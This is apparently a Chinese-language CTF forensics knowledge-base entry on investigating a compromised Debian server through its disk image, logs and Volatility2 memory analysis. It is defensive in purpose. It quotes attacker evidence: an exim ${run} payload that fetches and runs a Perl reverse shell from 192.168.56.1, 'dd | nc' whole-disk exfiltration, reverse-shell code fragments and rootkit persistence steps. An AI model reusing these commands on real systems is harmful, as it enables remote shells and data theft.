---
id: ctf-forensics-compromised-linux-server-image-logs-volatility
title: 被入侵 Linux 服务器离线取证流程：挂载 sda1 镜像查 auth.log/exim 日志 + Volatility2 Linux profile 跑 psaux/cpuinfo/netstat + bash_history 与 /tmp 落地文件还原攻击链
type: scenario
domain: ctf
path: ctf/forensics
technique: compromised-linux-server-disk-image-logs-volatility-netstat-workflow
tags:
- ctf
- forensics
- linux
- disk-image
- auth-log
- volatility2
- linux-netstat
- bash-history
- incident-response
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1343
  verified_at: '2026-12-17T03:07:30+08:00'
  notes: 已对照原文全文及图01-39核对：mount -o loop 挂载 sda1.img、/etc/issue=Debian GNU/Linux 5.0、dmesg 内核 2.6.26-2-686 (Debian 2.6.26-26lenny1)、auth.log 中 ulysses 从 192.168.56.1 暴破、exim 4.69 mainlog/rejectlog 关键行、Debian5010.zip 放 plugins/overlays/linux 后 LinuxDebian5010x86、linux_cpuinfo/linux_psaux/linux_netstat 输出（sh/2065→4444、nc/2169→8888、sh/2065 CLOSE→37202）、bash_history 与 /tmp c.pl、rk.tar install.sh 细节均与截图一致。原文未写受影响版本，未设 affected_versions 正确。无来源字段、无赛事名。
url: /docs/ctf/forensics/ctf-forensics-compromised-linux-server-image-logs-volatility/
draft: false
kb_aliases:
- 被入侵服务器取证
- Linux 服务器入侵取证流程
- sda1.img 挂载取证
- volatility linux_netstat
- linux_psaux
- exim 日志取证
- auth.log 暴破取证
---

## 一句话结论

拿到被入侵 Linux 服务器的磁盘镜像 + 内存镜像时，按「`mount -o loop sda1.img` 看 `/etc/issue`、`dmesg` 得发行版和内核 → `auth.log` 找 SSH 暴破账户与源 IP → exim `mainlog/rejectlog` 找恶意邮件 → Volatility2 装匹配发行版的 Linux profile，用 `linux_cpuinfo`/`linux_psaux`/`linux_netstat` 从 memdump 还原 CPU、进程与连接 → `/root/.bash_history` 与 `/tmp` 落地文件（c.pl、rk.tar）还原攻击者行为」的流程，可把多问服务器取证题串成完整攻击链。

## 原理

- **挂载磁盘镜像看系统信息**：`mount -o loop victoria-v8.sda1.img /mnt` 后可读 `/etc/issue`（Debian GNU/Linux 5.0）、`/var/log/dmesg`（Linux version 2.6.26-2-686 (Debian 2.6.26-26lenny1) …），确定发行版/内核——这也是后面选 Volatility profile 的依据。
- **auth.log 定位 SSH 暴破**：日志中大量 `Failed password for invalid user ulysses from 192.168.56.1 port 34445 ssh2`（含 `pam_unix(sshd:auth): authentication failure … rhost=192.168.56.1`），得出被攻击账户 `ulysses` 与攻击源 IP。
- **exim4 日志定位被攻击服务**：mainlog 有 `exim 4.69 daemon started … listening for SMTP on [127.0.0.1]:25`；rejectlog 有 `rejected from <root@local.com> H=(abcde.com) [192.168.56.101]: message too big: read=52724820 max=52428800`，其信封与 `Header0000..Header0007` 是海量 `~` 加重复的 `${run{…wget http://192.168.56.1/c.pl -O /tmp/c.pl; perl /tmp/c.pl 192.168.56.1 4444…}}`；mainlog 另有 `temporarily rejected MAIL <root@local.com>: failed to expand ACL string`。→ 被攻击服务是 exim4，攻击类型为 Exim 缓冲区溢出 CVE-2010-4344。
- **Volatility2 的 Linux profile**：Linux 内存镜像不能直接用自带的 Windows profile，必须把与目标内核匹配的 profile zip（此例 `Debian5010.zip`）放进 `volatility/plugins/overlays/linux/`，`python vol.py --info | grep Profile` 能看到 `LinuxDebian5010x86` 后才能对该镜像用 `linux_*` 插件。
- **三个常用 Linux 插件**：
  - `linux_cpuinfo`：`Processor 0: GenuineIntel Intel(R) Core(TM)2 CPU T7200 @ 2.00GHz`；
  - `linux_psaux`：进程 pid/uid/gid/arguments，可看到 `sh/2065`、`nc/2169` 等与连接对应的进程；
  - `linux_netstat`：socket 列表，与 `grep ESTABLISHED|LISTEN|CLOSE` 组合得出 `192.168.56.102:43327 ↔ 192.168.56.1:4444 ESTABLISHED (sh/2065)`、`192.168.56.102:56955 ↔ 192.168.56.1:8888 ESTABLISHED (nc/2169)` 等，确认目标 192.168.56.102 与攻击主机 192.168.56.1 的回连。
- **bash_history 看攻击者收获**：`/root/.bash_history` 有 `apt-get remove exim4*`、从 192.168.56.1 scp 并 `dpkg -i exim4_4.69-9_*.deb` 重装、`dd if=/dev/sda | nc 192.168.56.1 4444`、`dd if=/dev/sda1 | nc 192.168.56.1 4444`（整盘外传）、`netstat -ant`、`halt/reboot` 等。
- **/tmp 落地文件**：`c.pl` 是 Perl 反向 shell（`use Socket; socket(SOCKET, PF_INET, SOCK_STREAM, getprotobyname('tcp'))`；`connect(SOCKET, sockaddr_in($ARGV[1], inet_aton($ARGV[0])))`；`open(STDIN/STDOUT/STDERR, ">&SOCKET")`，文中称还生成 C 程序编译成 SUID 后门）；`rk.tar` 是 dropbear rootkit（静态 dropbear、busybox、mig、vars.sh、install.sh、procps/ 等），`install.sh` 把 dropbear/busybox/mig 复制到 `$rk_home_dir` 并 `chattr +ia`，再追加到 `/etc/init.d/boot.local` 等 init 文件，配一条 `iptables -I OUTPUT 1 -p tcp --dport 45295 -j DROP`（攻击者本意应是 INPUT/ACCEPT，写成了 OUTPUT/DROP）。

## 触发条件

- 题目/事件提供磁盘镜像（sda1.img）、内存镜像（memdump.img）、内核转储（kcore.img）及离线日志。
- 有 Volatility2 环境，能获得或制作与目标内核匹配的 Linux profile（此例为公开的 Debian 5.0 profile）。
- 镜像内日志未清空：auth.log、exim mainlog/rejectlog、bash_history 均存在。

## 利用步骤

1. `mount -o loop sda1.img /mnt`；`cat /mnt/etc/issue` → Debian GNU/Linux 5.0；`cd /mnt/var/log` 看 `dmesg` → 内核 2.6.26-2-686。
2. `cat /mnt/var/log/auth.log`，`grep "Failed password"` 找暴破账户 `ulysses` 与源 IP 192.168.56.1。
3. `cat /mnt/var/log/exim4/mainlog`、`rejectlog`：看 exim 版本、`message too big`、`H=(abcde.com) [192.168.56.101]`、Header 里的 `${run{...}}` → 判定被攻击服务与 CVE-2010-4344。
4. `git clone https://github.com/volatilityfoundation/volatility`；把 Debian5010.zip 放进 `volatility/plugins/overlays/linux/`；`python vol.py --info | grep Profile` 确认 `LinuxDebian5010x86`。
5. `python vol.py -f victoria-v8.memdump.img --profile=LinuxDebian5010x86 linux_cpuinfo`（CPU）；`linux_psaux > /home/info` 看进程；`linux_netstat` 加 `grep ESTABLISHED/LISTEN/CLOSE` 列连接状态与 pid/进程（sh/2065→4444、nc/2169→8888）。
6. `cat /mnt/root/.bash_history` 找 `dd if=/dev/sda1 | nc 192.168.56.1 4444` 等外传与重装 exim；`ls /mnt/tmp` 看 `c.pl`、`rk.tar`，`file`/`tar xvf`/`cat install.sh` 分析。
7. 把 IP 关系（攻击方 192.168.56.1 / 192.168.56.101，目标 192.168.56.102）、时间线与文件证据拼成完整攻击链。

## PoC

```bash
mount -o loop victoria-v8.sda1.img /mnt
cat /mnt/etc/issue; head -50 /mnt/var/log/dmesg
grep -i "Failed password" /mnt/var/log/auth.log | head
head -50 /mnt/var/log/exim4/mainlog; head -50 /mnt/var/log/exim4/rejectlog

git clone https://github.com/volatilityfoundation/volatility
unzip Debian5010.zip -d volatility/plugins/overlays/linux/
python vol.py --info | grep Profile
python vol.py -f victoria-v8.memdump.img --profile=LinuxDebian5010x86 linux_cpuinfo
python vol.py -f victoria-v8.memdump.img --profile=LinuxDebian5010x86 linux_psaux > /home/info
python vol.py -f victoria-v8.memdump.img --profile=LinuxDebian5010x86 linux_netstat | grep -E "ESTABLISHED|LISTEN|CLOSE"

cat /mnt/root/.bash_history
ls -l /mnt/tmp; cat /mnt/tmp/c.pl; tar xvf /mnt/tmp/rk.tar
```

## 变体与关联

- 关联：[[defense-forensics-sshd-log-bash-history-session-reconstruction]]（sshd 日志 + bash_history 会话还原）、[[defense-forensics-volatility2-linux-profile-build-module-dwarf-systemmap]]（无现成 profile 时现场制作）、[[defense-forensics-volatility2-linux-raw-vs-lime-address-space]]、[[ctf-forensics-linux-memory-rootkit-module-lsmod-moddump]]、[[ctf-forensics-pcap-shell-history-base64-nc-image-exfil]]。
- 变体：只有内存镜像没有磁盘镜像时，用 `linux_psaux`/`linux_netstat` 的进程与连接反推；只有日志时按 auth.log→exim 日志→bash_history 主线走。
- 边界：文中未使用 kcore.img；`linux_netstat` 输出的 pid/进程名依赖 profile 字段完整度；`rk.tar` 的完整 install.sh 只展示了片段。

## 检测与防御

- 取证侧：先挂镜像读 `/etc/issue` 与 `dmesg` 定版本再选 profile；日志与内存互相印证（auth.log IP ↔ netstat 连接 ↔ ps 进程）。
- 防护侧：SSH 禁用口令暴破（fail2ban/key-only）；及时修补 Exim 等对外服务；对磁盘整盘外传（`dd | nc`）做流量告警；`chattr +ia`、init 脚本改动、新增 iptables 规则可通过文件完整性监控发现。
- 检测：auth.log 大量 Failed password；exim rejectlog `message too big` 与 `${run{`；init 文件被追加 dropbear 启动行。
